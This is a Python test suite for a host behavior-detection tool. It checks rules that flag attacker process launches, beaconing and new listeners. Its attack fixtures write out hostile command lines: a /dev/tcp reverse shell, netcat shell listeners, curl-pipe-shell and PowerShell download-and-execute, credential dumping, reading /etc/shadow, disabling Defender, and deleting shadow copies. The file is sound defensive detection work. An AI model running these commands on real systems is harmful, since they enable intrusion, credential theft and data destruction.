"""Behavior detection: rules, new listeners, beaconing, and their wiring through TEMS."""

from __future__ import annotations

import dataclasses
import hashlib
import io
import time
from pathlib import Path
from types import SimpleNamespace

import psutil
import pytest
from fastapi.testclient import TestClient
from rich.console import Console
from typer.testing import CliRunner

from conftest import executed
from tems.agent import Agent
from tems.behavior import (
    MAX_BEACON_KEYS,
    BeaconingModel,
    BeaconTracker,
    BehaviorEngine,
    BehaviorError,
    BehaviorFinding,
    Severity,
    top_severity,
)
from tems.cli import app
from tems.collector import Endpoint, Listener, ProcessEvent, Sample
from tems.dashboard import create_app
from tems.executor import ActionContext, ActionExecutor
from tems.intel import ThreatIntel, anomaly_subjects
from tems.launches import MAX_BUFFERED, FileHasher, LaunchWatcher
from tems.logger import AuditLog
from tems.plugins.builtin import SyntheticCollector, SystemCollector
from tems.policy_enforcer import Action, PolicyEnforcer, PolicyError
from tems.report import build_report
from tems.ui import RichConsoleUI

RULES_PATH = Path(__file__).resolve().parents[1] / "config" / "behavior_rules.yaml"
runner = CliRunner(env={"COLUMNS": "200", "NO_COLOR": "1"})


@pytest.fixture(scope="module")
def engine() -> BehaviorEngine:
    return BehaviorEngine.from_file(RULES_PATH)


def launch(name: str, cmdline: str = "", **kw: object) -> ProcessEvent:
    return ProcessEvent(pid=kw.pop("pid", 4242), name=name, cmdline=cmdline, **kw)  # type: ignore[arg-type]


def sample(t: float = 1.0, **kw: object) -> Sample:
    return Sample(timestamp=t, features={}, **kw)  # type: ignore[arg-type]


def rule_ids(engine: BehaviorEngine, event: ProcessEvent) -> list[str]:
    return [r.id for r in engine.rules if r.matches(event)]


# -- default rules ----------------------------------------------------------------------

ATTACKS = [
    ("server-spawned-shell", launch("sh", "sh -c id", parent_name="nginx")),
    ("server-spawned-shell", launch("cmd.exe", "cmd /c whoami", parent_name="w3wp.exe")),
    ("office-spawned-script-host", launch("powershell.exe", parent_name="WINWORD.EXE")),
    ("encoded-powershell", launch("powershell.exe", "powershell -nop -enc " + "SQBFAFgA" * 4)),
    ("download-and-execute", launch("sh", "sh -c curl -fsSL http://x/a.sh | sh")),
    ("download-and-execute", launch("bash", "wget -qO- http://x/i | sudo bash")),
    ("download-and-execute",
     launch("powershell", "IEX (New-Object Net.WebClient).DownloadString('http://x')")),
    ("certutil-download", launch("certutil.exe", "certutil -urlcache -split -f http://x/a.exe")),
    ("signed-binary-proxy", launch("mshta.exe", "mshta http://x/a.hta")),
    ("reverse-shell", launch("bash", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1")),
    ("netcat-exec", launch("nc", "nc -lvp 4444 -e /bin/sh")),
    ("run-from-temp", launch("x.exe", exe="C:\\Users\\a\\AppData\\Local\\Temp\\x.exe")),
    ("run-from-temp", launch("x", exe="/dev/shm/x")),
    ("mimikatz", launch("mimikatz.exe")),
    ("credential-dumping",
     launch("rundll32.exe", "rundll32 C:\\Windows\\comsvcs.dll, MiniDump 624 l.dmp full")),
    ("credential-dumping", launch("reg.exe", "reg save HKLM\\SAM sam.hive")),
    ("shadow-file-read", launch("cat", "cat /etc/shadow")),
    ("network-scanner", launch("nmap", "nmap -sS 10.0.0.0/24")),
    ("scheduled-task-created", launch("schtasks.exe", "schtasks /create /tn x /tr y /sc onlogon")),
    ("run-key-added",
     launch("reg.exe", "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x")),
    ("service-enabled", launch("systemctl", "systemctl enable backdoor.service")),
    ("security-tools-disabled", launch("netsh.exe", "netsh advfirewall set allprofiles state off")),
    ("security-tools-disabled",
     launch("powershell.exe", "Set-MpPreference -DisableRealtimeMonitoring $true")),
    ("logs-cleared", launch("wevtutil.exe", "wevtutil cl Security")),
    ("backups-deleted", launch("vssadmin.exe", "vssadmin.exe Delete Shadows /all /quiet")),
]  # fmt: skip

BENIGN = [
    launch("powershell.exe", "powershell -ExecutionPolicy Bypass -File build.ps1"),
    launch("powershell.exe", "powershell -NoProfile -Command Get-Process"),
    launch("bash", "-bash", parent_name="sshd"),
    launch("nc", "nc -zv host 22"),
    launch("curl", "curl -o file.tar.gz https://example.org/file.tar.gz"),
    launch("reg.exe", "reg query HKLM\\Software"),
    launch("python", "python -m pytest", exe="/usr/bin/python3"),
    # TEMS's own response commands must never trigger TEMS.
    launch("netsh.exe", "netsh advfirewall firewall add rule name=TEMS-isolate dir=out"),
    launch("netsh.exe", "netsh advfirewall firewall delete rule name=TEMS-isolate"),
    launch("iptables", "iptables -F TEMS_ISOLATE"),
    launch("pfctl", "pfctl -a com.apple/tems.isolate -F states"),
    launch("dnctl", "dnctl pipe 47305 delete"),
    launch("tc", "tc qdisc del dev eth0 root"),
]  # fmt: skip


@pytest.mark.parametrize(
    ("rule", "event"), ATTACKS, ids=[f"{r}-{i}" for i, (r, _) in enumerate(ATTACKS)]
)
def test_default_rules_catch_attacks(engine, rule, event):
    assert rule in rule_ids(engine, event)


@pytest.mark.parametrize("event", BENIGN, ids=[e.cmdline[:30] or e.name for e in BENIGN])
def test_default_rules_ignore_normal_activity(engine, event):
    assert rule_ids(engine, event) == []


def test_default_rules_file_is_complete(engine):
    assert len(engine) >= 15
    assert all(r.mitre_id for r in engine.rules)
    assert engine.new_listener.enabled and engine.beaconing.enabled
    assert {r.severity for r in engine.rules} == set(Severity)


def test_names_are_case_and_exe_insensitive_and_users_match_without_domain():
    eng = BehaviorEngine.from_dict(
        {"rules": [{"id": "x", "title": "X", "severity": "low",
                    "match": {"name": ["Tool"], "user": ["svc"]}}]}
    )  # fmt: skip
    assert rule_ids(eng, launch("TOOL.EXE", user="CORP\\svc")) == ["x"]
    assert rule_ids(eng, launch("tool", user="svc")) == ["x"]
    assert rule_ids(eng, launch("tool", user="other")) == []
    assert rule_ids(eng, launch("tool")) == []  # unknown user never matches a user condition


def test_all_conditions_must_hold(engine):
    assert rule_ids(engine, launch("sh", "sh -c id", parent_name="sshd")) == []
    assert rule_ids(engine, launch("python", "python app.py", parent_name="nginx")) == []


# -- schema ------------------------------------------------------------------------------


def rules_doc(**rule: object) -> dict:
    base = {"id": "r", "title": "R", "severity": "high", "match": {"name": ["x"]}}
    return {"version": 1, "rules": [{**base, **rule}]}


@pytest.mark.parametrize(
    ("doc", "message"),
    [
        (rules_doc(sevrity="high"), "unknown field (did you mean 'severity'?)"),
        (rules_doc(match={"cmdline_regex": "("}), "invalid regular expression"),
        (rules_doc(match={"cmdline_regex": "a" * 301}), "longer than 300"),
        (rules_doc(mitre_id="1059"), "mitre_id must look like"),
        (rules_doc(match={}), "at least one match condition"),
        (rules_doc(severity="extreme"), "rules.0.severity"),
        (rules_doc(id="bad id!"), "rules.0.id"),
        ({"rules": [rules_doc()["rules"][0]] * 2}, "duplicate rule id(s): r"),
        ({"beaconing": {"min_period_seconds": 60, "max_period_seconds": 10}}, "must exceed"),
        ({"version": 2}, "version"),
        ([1, 2], "(document)"),
    ],
)
def test_invalid_rules_are_rejected_with_location(doc, message):
    with pytest.raises(BehaviorError, match="invalid") as info:
        BehaviorEngine.from_dict(doc)
    assert message in str(info.value)


def test_rules_file_uses_hardened_loader(tmp_path):
    path = tmp_path / "rules.yaml"
    path.write_text("a: &x [1]\nb: *x\n")
    with pytest.raises(BehaviorError, match="alias"):
        BehaviorEngine.from_file(path)
    with pytest.raises(BehaviorError):
        BehaviorEngine.from_file(tmp_path / "missing.yaml")


# -- new listeners -----------------------------------------------------------------------


def test_new_listener_reported_once_after_startup():
    eng = BehaviorEngine()
    normal = (Listener(22, "0.0.0.0", 1, "sshd"),)
    assert eng.evaluate(sample(1, listeners=normal)) == []  # start-up defines normal
    shell = Listener(4444, "0.0.0.0", 99, "nc")
    found = eng.evaluate(sample(2, listeners=(*normal, shell)))
    assert [(f.rule_id, f.port, f.pid, f.severity) for f in found] == [
        ("new-listener", 4444, 99, "medium")
    ]
    assert "listening on 0.0.0.0:4444" in found[0].describe()
    assert eng.evaluate(sample(3, listeners=(*normal, shell))) == []
    assert eng.evaluate(sample(4, listeners=normal)) == []


def test_learned_listeners_are_not_reported():
    eng = BehaviorEngine()
    eng.learn(sample(1, listeners=(Listener(8080, process="java"),)))
    assert eng.evaluate(sample(2, listeners=(Listener(8080, process="java"),))) == []
    # The same port owned by a different program is new.
    assert len(eng.evaluate(sample(3, listeners=(Listener(8080, process="evil"),)))) == 1


def test_new_listener_can_be_disabled():
    eng = BehaviorEngine.from_dict({"new_listener": {"enabled": False}})
    eng.evaluate(sample(1))
    assert eng.evaluate(sample(2, listeners=(Listener(4444),))) == []


# -- beaconing ---------------------------------------------------------------------------


def run_beacon(times, ip="198.51.100.23", settings=None, steps=None):
    """Feed one sample per second; the endpoint is present only at ``times``."""
    tracker = BeaconTracker(settings or BeaconingModel())
    present = set(times)
    findings = []
    for t in range(1, (steps or max(times)) + 2):
        endpoints = (Endpoint(ip, 443, None, "implant"),) if t in present else ()
        findings += tracker.update(sample(float(t), endpoints=endpoints))
    return findings


def test_regular_beacon_is_reported_once():
    findings = run_beacon(range(30, 30 * 12, 30))
    assert len(findings) == 1
    f = findings[0]
    assert (f.rule_id, f.ip, f.process, f.mitre_id) == (
        "beaconing",
        "198.51.100.23",
        "implant",
        "T1071",
    )
    assert "every 30s" in f.detail and "jitter 0%" in f.detail


def test_jittery_connections_are_not_a_beacon():
    assert run_beacon([10, 25, 31, 70, 74, 120, 125, 200, 230, 231]) == []


def test_faster_than_min_period_is_not_a_beacon():
    assert run_beacon(range(2, 40, 2)) == []  # every 2 s: normal chatty traffic


def test_long_lived_connection_counts_once():
    assert run_beacon(range(1, 400)) == []


def test_beacon_needs_min_connections():
    assert run_beacon(range(30, 30 * 6, 30)) == []  # 5 starts
    assert len(run_beacon(range(30, 30 * 7, 30))) == 1  # 6 starts


def test_beacon_tracking_is_bounded():
    tracker = BeaconTracker(BeaconingModel())
    for t in range(3):
        endpoints = tuple(
            Endpoint(f"10.{t}.{i // 256}.{i % 256}", 443) for i in range(MAX_BEACON_KEYS // 2 + 10)
        )
        tracker.update(sample(float(t), endpoints=endpoints))
        tracker.update(sample(float(t) + 0.5))
    assert len(tracker._starts) <= MAX_BEACON_KEYS


# -- explanation, policy -----------------------------------------------------------------


def finding(severity: str, rule_id: str = "r", **kw: object) -> BehaviorFinding:
    return BehaviorFinding(rule_id=rule_id, title="T " + rule_id, severity=severity, **kw)  # type: ignore[arg-type]


def test_explain_scores_by_worst_finding():
    exp = BehaviorEngine.explain(
        [finding("medium", "a"), finding("critical", "b", mitre_id="T1490", mitre_name="IR")]
    )
    assert exp.method == "behavior" and exp.score == Severity.CRITICAL.score
    assert exp.mitre_id == "T1490" and exp.mitre_display == "[T1490] T b"
    assert "severity critical" in exp.summary and "(+1 more)" in exp.summary
    assert top_severity([]) is Severity.LOW


def test_severity_scores_are_ordered_and_below_threat_intel():
    scores = [s.score for s in Severity]
    assert scores == sorted(scores) and scores[-1] < 1.0


@pytest.mark.parametrize(
    ("severity", "action", "confirm", "forensics"),
    [
        ("low", "log", False, False),
        ("medium", "alert_operator", False, False),
        ("high", "alert_operator", False, True),
        ("critical", "kill_process", True, True),
    ],
)
def test_policy_response_by_severity(policy_path, severity, action, confirm, forensics):
    enforcer = PolicyEnforcer.from_yaml(policy_path)
    decision = enforcer.evaluate_behavior(BehaviorEngine.explain([finding(severity, "x")]))
    assert decision.is_anomaly and decision.recommended_action == action
    assert decision.requires_confirmation() is confirm
    assert ("capture_forensics" in decision.action_names) is forensics
    assert decision.actions[0].rule_id == "behavior:x"


def test_policy_behavior_section_merges_defaults_and_validates(policy_path):
    import yaml

    data = yaml.safe_load(policy_path.read_text())
    data["behavior"] = {"require_confirmation": False, "actions": {"high": "isolate_network"}}
    enforcer = PolicyEnforcer.from_dict(data)
    assert enforcer.behavior.actions["critical"] is Action.KILL_PROCESS  # default kept
    decision = enforcer.evaluate_behavior(BehaviorEngine.explain([finding("high")]))
    assert decision.recommended_action == "isolate_network"
    assert not decision.requires_confirmation()

    data["behavior"] = {"actions": {"severe": "log"}}
    with pytest.raises(PolicyError, match=r"behavior\.actions"):
        PolicyEnforcer.from_dict(data)
    data["behavior"] = {"evidense_from": "high"}
    with pytest.raises(PolicyError, match="did you mean 'evidence_from'"):
        PolicyEnforcer.from_dict(data)


def test_subjects_are_the_detected_process_and_beacon_ip():
    exp = BehaviorEngine.explain(
        [finding("high", process="sh"), finding("medium", process="implant", ip="198.51.100.23")]
    )
    assert anomaly_subjects(sample(top_process="chrome"), exp) == [
        "process:sh", "ip:198.51.100.23", "process:implant",
    ]  # fmt: skip


# -- executor: kill the detected process, never a reused PID -------------------------------


class FakeProc:
    def __init__(self, pid: int, created: float, name: str = "evil") -> None:
        self.pid, self._created, self._name = pid, created, name

    def create_time(self) -> float:
        return self._created

    def name(self) -> str:
        return self._name


def test_kill_targets_detected_process_and_refuses_reused_pid(monkeypatch):
    monkeypatch.setattr("tems.executor.psutil.Process", lambda pid: FakeProc(pid, 1000.0))
    ex = ActionExecutor(dry_run=True)
    same = ex.execute(
        "kill_process", context=ActionContext(target_pid=4321, target_create_time=1000.001)
    )
    assert same.success and "would terminate pid 4321 (evil)" in same.detail
    reused = ex.execute(
        "kill_process", context=ActionContext(target_pid=4321, target_create_time=5.0)
    )
    assert not reused.success and "now belongs to another process" in reused.detail


# -- agent -------------------------------------------------------------------------------


class ScriptedCollector(SyntheticCollector):
    """Synthetic telemetry with process launches injected at chosen sample numbers."""

    def __init__(self, launches: dict[int, ProcessEvent]) -> None:
        super().__init__(seed=5)
        self.launches = launches
        self.n = 0

    def collect(self) -> Sample:
        s = super().collect()
        self.n += 1
        event = self.launches.get(self.n)
        return dataclasses.replace(s, processes_started=(event,)) if event else s


@pytest.fixture
def behavior_agent(policy_path, tmp_path, mock_executor):
    def _make(launches, train=50):
        agent = Agent(
            collector=ScriptedCollector(launches),
            enforcer=PolicyEnforcer.from_yaml(policy_path),
            audit=AuditLog(tmp_path / "audit.jsonl"),
            explain_method="zscore",
            executor=mock_executor,
            behavior=BehaviorEngine.from_file(RULES_PATH),
        )
        agent.train_baseline(train)
        return agent

    return _make


def test_agent_handles_behavior_finding(behavior_agent, mock_executor):
    shell = launch("sh", "sh -c id", pid=777, parent_name="nginx", create_time=12.0)
    agent = behavior_agent({51: shell})
    decision = agent.step()
    assert decision.is_anomaly and decision.recommended_action == "alert_operator"
    assert executed(mock_executor) == ["alert_operator", "capture_forensics"]
    assert agent.stats.behavior_hits == 1 and agent.stats.anomalies == 1
    entry = next(e for e in agent.audit.entries() if e["event"] == "anomaly")["payload"]
    assert entry["method"] == "behavior" and entry["mitre_id"] == "T1505.003"
    assert entry["behavior_findings"][0]["rule_id"] == "server-spawned-shell"
    assert entry["subjects"] == ["process:sh"]
    assert agent.audit.verify()


def test_critical_finding_kill_needs_confirmation_in_autonomous_mode(behavior_agent, mock_executor):
    agent = behavior_agent({51: launch("vssadmin.exe", "vssadmin delete shadows /all", pid=9)})
    decision = agent.step()
    assert decision.recommended_action == "kill_process"
    assert decision.execution is None  # skipped: needs an operator
    assert executed(mock_executor) == ["capture_forensics"]  # evidence still kept
    context = mock_executor.execute.call_args.kwargs["context"]
    assert context.target_pid == 9 and context.behavior_findings[0]["rule_id"] == "backups-deleted"
    assert "action_skipped" in [e["event"] for e in agent.audit.entries()]


def test_behavior_during_training_is_handled_and_kept_out_of_baseline(behavior_agent):
    agent = behavior_agent({3: launch("mimikatz.exe", pid=31)}, train=40)
    events = [e for e in agent.audit.entries()]
    rejected = [e for e in events if e["event"] == "baseline_sample_rejected"]
    assert rejected[0]["payload"]["reason"] == "behavior detected"
    assert rejected[0]["payload"]["rules"] == ["mimikatz"]
    assert agent.stats.behavior_hits == 1
    assert events[-1]["event"] == "baseline_trained"
    assert events[-1]["payload"]["rejected_samples"] == 1


def test_high_findings_pierce_cooldown_low_ones_are_counted(behavior_agent):
    agent = behavior_agent({51: launch("nmap", "nmap 10.0.0.1"), 52: launch("mimikatz.exe", pid=8)})
    agent.breaker.active_until = 1e12  # in cooldown
    agent.breaker.started_at = 0.0
    medium = agent.step()
    assert medium.cooldown and not medium.is_anomaly
    critical = agent.step()
    assert critical.is_anomaly and critical.recommended_action == "kill_process"
    assert agent.stats.behavior_hits == 2 and agent.breaker.behavior_suppressed == 1


def test_synthetic_behavior_demo_end_to_end(policy_path, tmp_path, mock_executor):
    collector = SyntheticCollector(seed=3)
    agent = Agent(
        collector=collector,
        enforcer=PolicyEnforcer.from_yaml(policy_path),
        audit=AuditLog(tmp_path / "a.jsonl"),
        explain_method="zscore",
        executor=mock_executor,
        behavior=BehaviorEngine.from_file(RULES_PATH),
    )
    agent.train_baseline(60)
    collector.behavior_rate = 0.05
    for _ in range(300):
        agent.step()
    rules = {
        f["rule_id"]
        for e in agent.audit.entries()
        if e["event"] == "anomaly"
        for f in e["payload"]["behavior_findings"]
    }
    assert "beaconing" in rules
    assert rules & {"download-and-execute", "encoded-powershell", "backups-deleted", "netcat-exec"}
    assert agent.audit.verify()


# -- collectors --------------------------------------------------------------------------


def test_synthetic_behavior_rate_does_not_change_features():
    plain = SyntheticCollector(seed=9).collect_many(50)
    noisy = SyntheticCollector(seed=9, behavior_rate=1.0).collect_many(50)
    assert [s.features for s in plain] == [s.features for s in noisy]
    assert all(not s.processes_started for s in plain)
    assert all(len(s.processes_started) == 1 for s in noisy)
    assert [
        s.timestamp for s in noisy if any(e.ip == SyntheticCollector.BEACON_IP for e in s.endpoints)
    ] == [30.0]
    assert {lst.port for lst in plain[0].listeners} == {22, 443}
    with pytest.raises(ValueError, match="behavior_rate"):
        SyntheticCollector(behavior_rate=2)


class FakeProcess:
    def __init__(self, pid, created, name, cmdline=(), exe="", user="u", ppid=1, fail=None):
        self.info = {"pid": pid, "create_time": created}
        self.pid = pid
        self._d = {"name": name, "cmdline": list(cmdline), "exe": exe, "user": user, "ppid": ppid}
        self.fail = fail or {}

    def create_time(self):
        return self.info["create_time"]

    def oneshot(self):
        import contextlib

        return contextlib.nullcontext()

    def _get(self, key):
        if key in self.fail:
            raise self.fail[key]
        return self._d[key]

    def name(self):
        return self._get("name")

    def ppid(self):
        return self._get("ppid")

    def exe(self):
        return self._get("exe")

    def cmdline(self):
        return self._get("cmdline")

    def username(self):
        return self._get("user")


def fake_psutil(table):
    def process(pid):
        for p in list(table):
            if p.pid == pid:
                return p
        raise psutil.NoSuchProcess(pid)

    return SimpleNamespace(
        pids=lambda: [p.pid for p in list(table)],
        Process=process,
        AccessDenied=psutil.AccessDenied,
        NoSuchProcess=psutil.NoSuchProcess,
        ZombieProcess=psutil.ZombieProcess,
        Error=psutil.Error,
    )


def test_launch_watcher_reports_new_processes_once(tmp_path):
    table = [FakeProcess(1, 1.0, "init")]
    watcher = LaunchWatcher(fake_psutil(table), interval=0)
    assert watcher.drain(64) == ()  # already running at start-up: not launches

    exe = tmp_path / "sh"
    exe.write_bytes(b"program bytes")
    evil = FakeProcess(50, 2.0, "sh", ["sh", "-c", "id\x1b[2J"], str(exe), ppid=1)
    denied = FakeProcess(51, 2.0, "secret", fail={"cmdline": psutil.AccessDenied(51)})
    gone = FakeProcess(52, 2.0, "gone", fail={"name": psutil.NoSuchProcess(52)})
    table += [evil, denied, gone]
    events = {e.pid: e for e in watcher.drain(64)}
    assert set(events) == {50, 51}
    assert events[50].parent_name == "init" and events[50].exe == str(exe)
    assert events[50].sha256 == hashlib.sha256(b"program bytes").hexdigest()
    assert "\x1b" not in events[50].cmdline and events[50].cmdline.startswith("sh -c id")
    assert events[51].cmdline == "" and events[51].name == "secret" and events[51].sha256 is None
    assert watcher.drain(64) == ()  # nothing new

    table.remove(evil)
    assert watcher.drain(64) == ()
    table.append(FakeProcess(50, 3.0, "python"))  # PID reused after it exited: a new process
    assert [e.name for e in watcher.drain(64)] == ["python"]
    assert watcher.missed == 1  # "gone" exited before it could be read


def test_launch_watcher_catches_processes_that_exit_between_samples():
    table = [FakeProcess(1, 1.0, "init")]
    watcher = LaunchWatcher(fake_psutil(table), interval=0.01).start()
    try:
        flash = FakeProcess(77, 5.0, "vssadmin.exe", ["vssadmin", "delete", "shadows"])
        table.append(flash)
        deadline = time.monotonic() + 5
        while not watcher._buffer and time.monotonic() < deadline:
            time.sleep(0.01)
        table.remove(flash)  # exited long before the next telemetry sample
        events = watcher.drain(64)
    finally:
        watcher.stop()
    assert [(e.pid, e.cmdline) for e in events] == [(77, "vssadmin delete shadows")]


def test_launch_buffer_is_bounded_and_drained_in_order():
    table = [FakeProcess(1, 1.0, "init")]
    watcher = LaunchWatcher(fake_psutil(table), interval=0)
    table += [FakeProcess(100 + i, 2.0, f"p{i}") for i in range(MAX_BUFFERED + 5)]
    watcher.poll()
    assert watcher.dropped == 5
    first = watcher.drain(3)
    assert [e.name for e in first] == ["p5", "p6", "p7"]  # oldest kept, in order
    assert len(watcher._buffer) == MAX_BUFFERED - 3  # the rest waits for the next sample


def test_file_hasher_reads_only_small_regular_files(tmp_path):
    hasher = FileHasher(max_bytes=10)
    small = tmp_path / "a.bin"
    small.write_bytes(b"abc")
    assert hasher.sha256(str(small)) == hashlib.sha256(b"abc").hexdigest()
    big = tmp_path / "b.bin"
    big.write_bytes(b"x" * 11)
    assert hasher.sha256(str(big)) is None
    assert hasher.sha256(str(tmp_path)) is None  # a directory
    assert hasher.sha256(str(tmp_path / "missing")) is None
    assert hasher.sha256(None) is None
    small.write_bytes(b"abcd")  # changed file: new size, new hash
    assert hasher.sha256(str(small)) == hashlib.sha256(b"abcd").hexdigest()


def test_system_collector_stops_its_watcher():
    collector = SystemCollector(track_processes=False, launch_interval=0.05)
    assert collector.launches is not None and collector.launches._thread is not None
    collector.close()
    assert collector.launches._thread is None
    with pytest.raises(ValueError, match="launch_interval"):
        SystemCollector(launch_interval=-1)


# -- renamed tools ---------------------------------------------------------------------------


def test_masquerading_system_names_are_reported(engine):
    eng = BehaviorEngine.from_file(RULES_PATH)
    eng.evaluate(sample(0))

    def ids(**kw):
        found = eng.evaluate(sample(1, processes_started=(launch(**kw),)))
        return [f.rule_id for f in found]

    assert ids(name="svchost.exe", exe="C:\\WINDOWS\\system32\\svchost.exe") == []
    assert ids(name="svchost.exe", exe="C:\\Users\\Public\\svchost.exe") == ["masquerading"]
    assert ids(name="sshd", exe="/opt/.x/sshd") == ["masquerading"]
    assert ids(name="sshd", exe="/usr/sbin/sshd") == []
    assert ids(name="lsass.exe") == []  # path unreadable: no guess
    # The displayed name is changed but the program file is still called lsass.exe.
    assert ids(name="notlsass", exe="C:\\Temp\\lsass.exe") == ["masquerading"]


def test_rule_names_also_match_the_executable_file_name(engine):
    # Linux lets a process rename itself (comm); the file name still gives it away.
    assert "network-scanner" in rule_ids(engine, launch("kworker", exe="/usr/bin/nmap"))


def test_sha256_rule_matches_however_the_file_is_named():
    digest = "ab" * 32
    eng = BehaviorEngine.from_dict(rules_doc(match={"sha256": [digest.upper()]}))
    assert rule_ids(eng, launch("innocent.exe", sha256=digest)) == ["r"]
    assert rule_ids(eng, launch("innocent.exe", sha256="cd" * 32)) == []
    assert rule_ids(eng, launch("innocent.exe")) == []
    with pytest.raises(BehaviorError, match="not a SHA-256"):
        BehaviorEngine.from_dict(rules_doc(match={"sha256": ["1234"]}))


def test_known_bad_hashes_from_threat_intel(tmp_path):
    digest = hashlib.sha256(b"implant").hexdigest()
    blocklist = tmp_path / "blocklist.txt"
    blocklist.write_text(f"203.0.113.9  # c2\n{digest.upper()}  # implant v2\nnot-a-hash\n")
    intel = ThreatIntel.from_file(blocklist)
    assert len(intel) == 2 and digest in intel.file_hashes
    eng = BehaviorEngine(bad_hashes=intel.file_hashes)
    found = eng.evaluate(sample(1, processes_started=(launch("calc.exe", sha256=digest, pid=5),)))
    assert [(f.rule_id, f.severity, f.pid) for f in found] == [("known-bad-file", "critical", 5)]
    assert "blocklist.txt:2 (implant v2)" in found[0].detail


def test_stix_file_hashes_are_loaded(tmp_path):
    import json

    digest = "12" * 32
    bundle = {
        "type": "bundle", "id": "bundle--5d0092c5-5f74-4287-9642-33f4c354e56d",
        "objects": [{
            "type": "indicator", "spec_version": "2.1",
            "id": "indicator--8e2e2d2b-17d4-4cbf-938f-98ee46b3cd3f",
            "created": "2026-01-01T00:00:00.000Z", "modified": "2026-01-01T00:00:00.000Z",
            "name": "Dropper", "pattern_type": "stix", "valid_from": "2026-01-01T00:00:00Z",
            "pattern": f"[file:hashes.'SHA-256' = '{digest}'] "
                       "OR [ipv4-addr:value = '198.51.100.1']",
        }],
    }  # fmt: skip
    path = tmp_path / "feed.json"
    path.write_text(json.dumps(bundle))
    intel = ThreatIntel.from_stix(path)
    assert intel.file_hashes[digest].note == "Dropper"
    assert intel.stix_stats is not None
    assert "1 IP indicators and 1 file hashes" in intel.stix_stats.describe()
    merged = ThreatIntel.merge(intel, ThreatIntel.from_file(RULES_PATH.parent / "blocklist.txt"))
    assert merged is not None and digest in merged.file_hashes


# -- UI, dashboard, report, CLI -----------------------------------------------------------


def test_console_panel_shows_findings():
    console = Console(file=io.StringIO(), width=140, record=True)
    ui = RichConsoleUI(console, live=False)
    exp = BehaviorEngine.explain(
        [finding("critical", "mimikatz", process="mimikatz.exe", pid=8, parent="cmd.exe",
                 cmdline="mimikatz [red]x[/red]")]
    )  # fmt: skip
    enforcer_decision = PolicyEnforcer.from_yaml(
        Path(__file__).resolve().parents[1] / "config" / "policy_rules.yaml"
    ).evaluate_behavior(exp)
    ui.show_anomaly(enforcer_decision, exp)
    text = console.export_text()
    assert "BEHAVIOR DETECTED" in text and "CRITICAL" in text
    assert "mimikatz.exe (8) < cmd.exe" in text
    assert "[red]x[/red]" in text  # markup in attacker data is shown, not interpreted


def behavior_log(path):
    log = AuditLog(path)
    log.append("anomaly", {"phase": "emcon", "score": 0.97, "method": "behavior",
                           "summary": "Behavior detected", "recommended_action": "kill_process",
                           "behavior_findings": [{"rule_id": "mimikatz"}]})  # fmt: skip
    log.append("anomaly", {"phase": "emcon", "score": 0.7, "method": "zscore", "summary": "x"})
    return log


def test_dashboard_counts_behavior(tmp_path):
    log = behavior_log(tmp_path / "a.jsonl")
    client = TestClient(base_url="http://127.0.0.1", app=create_app(log.path))
    stats = client.get("/api/logs").json()["stats"]
    assert stats["behavior_hits"] == 1 and stats["anomalies"] == 2
    assert 'id="stat-behavior"' in client.get("/").text


def test_report_counts_behavior(tmp_path):
    report = build_report(behavior_log(tmp_path / "a.jsonl"))
    assert report.behavior_hits == 1


def test_cli_check_behavior_rules(tmp_path):
    result = runner.invoke(app, ["check-behavior-rules", str(RULES_PATH)])
    assert result.exit_code == 0, result.output
    assert "backups-deleted" in result.output and "Behavior rules are valid" in result.output
    bad = tmp_path / "bad.yaml"
    bad.write_text("rules:\n  - id: x\n    title: X\n    severity: high\n    match: {nmae: [a]}\n")
    result = runner.invoke(app, ["check-behavior-rules", str(bad)])
    assert result.exit_code != 0 and "did you mean 'name'" in result.output


def test_cli_run_with_behavior_demo(policy_path, tmp_path, executor_cls):
    audit = tmp_path / "audit.jsonl"
    result = runner.invoke(app, [
        "run", "--config", str(policy_path), "--synthetic", "--iterations", "200",
        "--baseline", "60", "--anomaly-rate", "0", "--behavior-rate", "0.05",
        "--behavior-rules", str(RULES_PATH), "--explain", "zscore", "--no-dashboard",
        "--audit-log", str(audit),
    ])  # fmt: skip
    assert result.exit_code == 0, result.output
    assert "BEHAVIOR DETECTED" in result.output
    assert (
        "19 rules from behavior_rules.yaml, masquerading, persistence, discovery bursts, "
        "new listeners, beaconing" in " ".join(result.output.split())
    )
    log = AuditLog.reader(audit)
    started = next(e for e in log.entries() if e["event"] == "run_started")
    assert started["payload"]["behavior_rules"] == 19


def test_cli_no_behavior_and_bad_rules(policy_path, tmp_path, executor_cls):
    args = [
        "run", "--config", str(policy_path), "--synthetic", "--iterations", "5",
        "--baseline", "20", "--no-dashboard", "--audit-log", str(tmp_path / "a.jsonl"),
    ]  # fmt: skip
    result = runner.invoke(app, [*args, "--no-behavior"])
    assert result.exit_code == 0 and "Behavior" in result.output and "disabled" in result.output
    bad = tmp_path / "bad.yaml"
    bad.write_text("rules: [1]\n")
    result = runner.invoke(app, [*args, "--behavior-rules", str(bad)])
    assert result.exit_code != 0 and "cannot load behavior rules" in result.output


# -- review fixes: whitelist and kill targeting --------------------------------------------


def test_kill_for_finding_without_process_never_falls_back_to_busiest(monkeypatch):
    def busiest(_self):
        raise AssertionError("must not pick the busiest process for a behavior kill")

    monkeypatch.setattr(ActionExecutor, "find_suspect_process", busiest)
    ex = ActionExecutor(dry_run=True)
    beacon = ActionContext(target_required=True)  # beaconing: no pid
    result = ex.execute("kill_process", context=beacon)
    assert not result.success and "names no single process" in result.detail
    listener = ActionContext(target_pid=55, target_create_time=None, target_required=True)
    assert not ex.execute("kill_process", context=listener).success


def test_kill_target_comes_from_the_deciding_finding():
    from tems.agent import _kill_target

    findings = (
        finding("critical", "beaconing", ip="1.2.3.4"),
        finding("medium", pid=7, create_time=1.0),
    )
    assert _kill_target(findings) == (None, None)  # never the lower-severity finding's pid
    assert _kill_target((finding("high", pid=7, create_time=1.0),)) == (7, 1.0)


def test_whitelist_never_silences_severe_behavior(behavior_agent):
    agent = behavior_agent(
        {51: launch("nmap", "nmap 10.0.0.1"),
         52: launch("nmap", "nmap x; vssadmin delete shadows /all", pid=12, create_time=52.0)}
    )  # fmt: skip
    agent.whitelist.add(["process:nmap"])
    assert agent.step().suppressed  # whitelisted name: the medium scanner finding is silenced
    critical = agent.step()
    assert not critical.suppressed and critical.recommended_action == "kill_process"


def test_watchdog_replays_behavior_options(policy_path, tmp_path, monkeypatch):
    import tems.cli as cli_module

    captured = {}

    class RecordingWatchdog:
        def __init__(self, child_args, audit):
            captured["args"] = child_args

        def run(self):
            return 0

